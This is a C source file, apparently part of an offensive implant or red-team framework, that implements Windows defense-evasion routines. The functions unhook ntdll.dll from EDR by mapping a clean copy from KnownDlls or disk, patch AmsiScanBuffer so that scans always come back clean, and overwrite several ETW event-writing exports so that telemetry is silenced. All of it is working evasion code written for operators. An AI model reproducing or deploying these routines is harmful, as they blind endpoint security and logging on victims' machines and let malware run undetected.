#include "../../include/prism.h"

// Unhook ntdll via KnownDlls section object.
// Opens \KnownDlls\ntdll.dll as a section and maps it — no filesystem
// access, so EDR hooks on CreateFileA("ntdll.dll") are bypassed entirely.
// Falls back to disk-based unhooking if KnownDlls fails.
BOOL evasion_unhook_ntdll(void) {
    HMODULE hNtdll = resolve_ntdll();
    if (!hNtdll) return FALSE;

    typedef struct { USHORT Length; USHORT MaximumLength; PWSTR Buffer; } USTR;
    typedef struct { ULONG Length; HANDLE RootDirectory; USTR* ObjectName; ULONG Attributes; PVOID SecurityDescriptor; PVOID SecurityQualityOfService; } OBJATTR;

    typedef NTSTATUS(NTAPI* NtOpenSection_t)(PHANDLE, ACCESS_MASK, OBJATTR*);
    typedef NTSTATUS(NTAPI* NtMapViewOfSection_t)(HANDLE, HANDLE, PVOID*, ULONG_PTR, SIZE_T,
                                                   PLARGE_INTEGER, PSIZE_T, DWORD, ULONG, ULONG);

    NtOpenSection_t pNtOpenSection = (NtOpenSection_t)resolve_get_proc(hNtdll, "NtOpenSection");
    NtMapViewOfSection_t pNtMapView = (NtMapViewOfSection_t)resolve_get_proc(hNtdll, "NtMapViewOfSection");

    LPVOID clean = NULL;

    if (pNtOpenSection && pNtMapView) {
        WCHAR sec_name_buf[] = L"\\KnownDlls\\ntdll.dll";
        USTR section_name;
        section_name.Buffer = sec_name_buf;
        section_name.Length = (USHORT)(wcslen(sec_name_buf) * sizeof(WCHAR));
        section_name.MaximumLength = section_name.Length + sizeof(WCHAR);

        OBJATTR oa = { sizeof(OBJATTR), NULL, &section_name, 0x40 /* OBJ_CASE_INSENSITIVE */, NULL, NULL };

        HANDLE hSection = NULL;
        NTSTATUS status = pNtOpenSection(&hSection, SECTION_MAP_READ, &oa);

        if (status == 0 && hSection) {
            SIZE_T view_size = 0;
            PVOID base_addr = NULL;
            status = pNtMapView(hSection, GetCurrentProcess(), &base_addr,
                                0, 0, NULL, &view_size, 1 /* ViewShare */, 0, PAGE_READONLY);

            if (status == 0 && base_addr)
                clean = base_addr;

            CloseHandle(hSection);
        }
    }

    // Fallback: read from disk if KnownDlls failed
    HANDLE hFile = INVALID_HANDLE_VALUE;
    HANDLE hMap = NULL;
    if (!clean) {
        hFile = CreateFileA("C:\\Windows\\System32\\ntdll.dll",
                            GENERIC_READ, FILE_SHARE_READ, NULL,
                            OPEN_EXISTING, 0, NULL);
        if (hFile == INVALID_HANDLE_VALUE) return FALSE;

        hMap = CreateFileMappingA(hFile, NULL, PAGE_READONLY, 0, 0, NULL);
        if (!hMap) { CloseHandle(hFile); return FALSE; }

        clean = MapViewOfFile(hMap, FILE_MAP_READ, 0, 0, 0);
        if (!clean) { CloseHandle(hMap); CloseHandle(hFile); return FALSE; }
    }

    // Overwrite hooked .text section with clean copy
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)clean;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((PBYTE)clean + dos->e_lfanew);
    PIMAGE_SECTION_HEADER section = IMAGE_FIRST_SECTION(nt);

    BOOL patched = FALSE;
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (strcmp((char*)section[i].Name, ".text") == 0) {
            LPVOID target = (PBYTE)hNtdll + section[i].VirtualAddress;
            LPVOID source;
            DWORD size;
            if (hFile == INVALID_HANDLE_VALUE) {
                // KnownDlls section is mapped as an image: address by VirtualAddress.
                source = (PBYTE)clean + section[i].VirtualAddress;
                size = section[i].Misc.VirtualSize;
            } else {
                // Disk file mapping: address by PointerToRawData, and read at
                // most SizeOfRawData bytes — VirtualSize can be larger (virtual
                // padding) and reading it would run off the raw data into the
                // next section or off the mapping.
                source = (PBYTE)clean + section[i].PointerToRawData;
                size = section[i].SizeOfRawData;
            }

            DWORD old;
            if (VirtualProtect(target, size, PAGE_EXECUTE_READWRITE, &old)) {
                memcpy(target, source, size);
                VirtualProtect(target, size, old, &old);
                patched = TRUE;
            }
            break;
        }
    }

    UnmapViewOfFile(clean);
    if (hMap) CloseHandle(hMap);
    if (hFile != INVALID_HANDLE_VALUE) CloseHandle(hFile);

    // Report failure honestly if we never patched — operators must not believe
    // hooks are cleared when the section lookup missed.
    return patched;
}

// Patch AMSI AmsiScanBuffer to return AMSI_RESULT_CLEAN
BOOL evasion_patch_amsi(void) {
    HMODULE hAmsi = resolve_get_module("amsi.dll");
    if (!hAmsi) return TRUE; // not loaded, nothing to patch

    PVOID addr = resolve_get_proc(hAmsi, "AmsiScanBuffer");
    if (!addr) return FALSE;

    // xor eax, eax; ret (returns S_OK / AMSI_RESULT_CLEAN)
#ifdef _WIN64
    BYTE patch[] = { 0x48, 0x31, 0xC0, 0xC3 }; // xor rax, rax; ret
#else
    BYTE patch[] = { 0x31, 0xC0, 0xC3 };        // xor eax, eax; ret
#endif

    DWORD old;
    if (!VirtualProtect(addr, sizeof(patch), PAGE_EXECUTE_READWRITE, &old))
        return FALSE;

    memcpy(addr, patch, sizeof(patch));
    VirtualProtect(addr, sizeof(patch), old, &old);
    return TRUE;
}

// Patch ETW. EtwEventWrite is the headline — covering the user-mode
// provider hub. EtwEventWriteFull and EtwEventWriteEx are exported
// side-by-side and emit on the same providers; nuking only EtwEventWrite
// leaves events flowing through the latter. We also patch the per-thread
// enable bit (EtwEventWriteNoRegistration / EtwEventWriteUMSecurityEvent)
// so a defender that registers a custom provider post-init still hits
// our short-circuit. (Review #20.)
static BOOL patch_one_etw_export(HMODULE hNtdll, const char* name) {
    PVOID addr = resolve_get_proc(hNtdll, name);
    if (!addr) return FALSE;
    DWORD old;
#ifdef _WIN64
    BYTE patch[] = { 0x48, 0x31, 0xC0, 0xC3 }; // xor rax,rax; ret
#else
    BYTE patch[] = { 0x31, 0xC0, 0xC3 };
#endif
    if (!VirtualProtect(addr, sizeof(patch), PAGE_EXECUTE_READWRITE, &old))
        return FALSE;
    memcpy(addr, patch, sizeof(patch));
    VirtualProtect(addr, sizeof(patch), old, &old);
    return TRUE;
}

BOOL evasion_patch_etw(void) {
    HMODULE hNtdll = resolve_ntdll();
    if (!hNtdll) return FALSE;

    patch_one_etw_export(hNtdll, "EtwEventWrite");
    patch_one_etw_export(hNtdll, "EtwEventWriteFull");
    patch_one_etw_export(hNtdll, "EtwEventWriteEx");
    patch_one_etw_export(hNtdll, "EtwEventWriteNoRegistration");
    patch_one_etw_export(hNtdll, "EtwWriteUMSecurityEvent");
    // EtwSendTraceBuffer takes the same in-process path; cover it too
    // since some .NET runtime events route through it.
    patch_one_etw_export(hNtdll, "EtwpSendTraceBuffer");
    return TRUE;
}
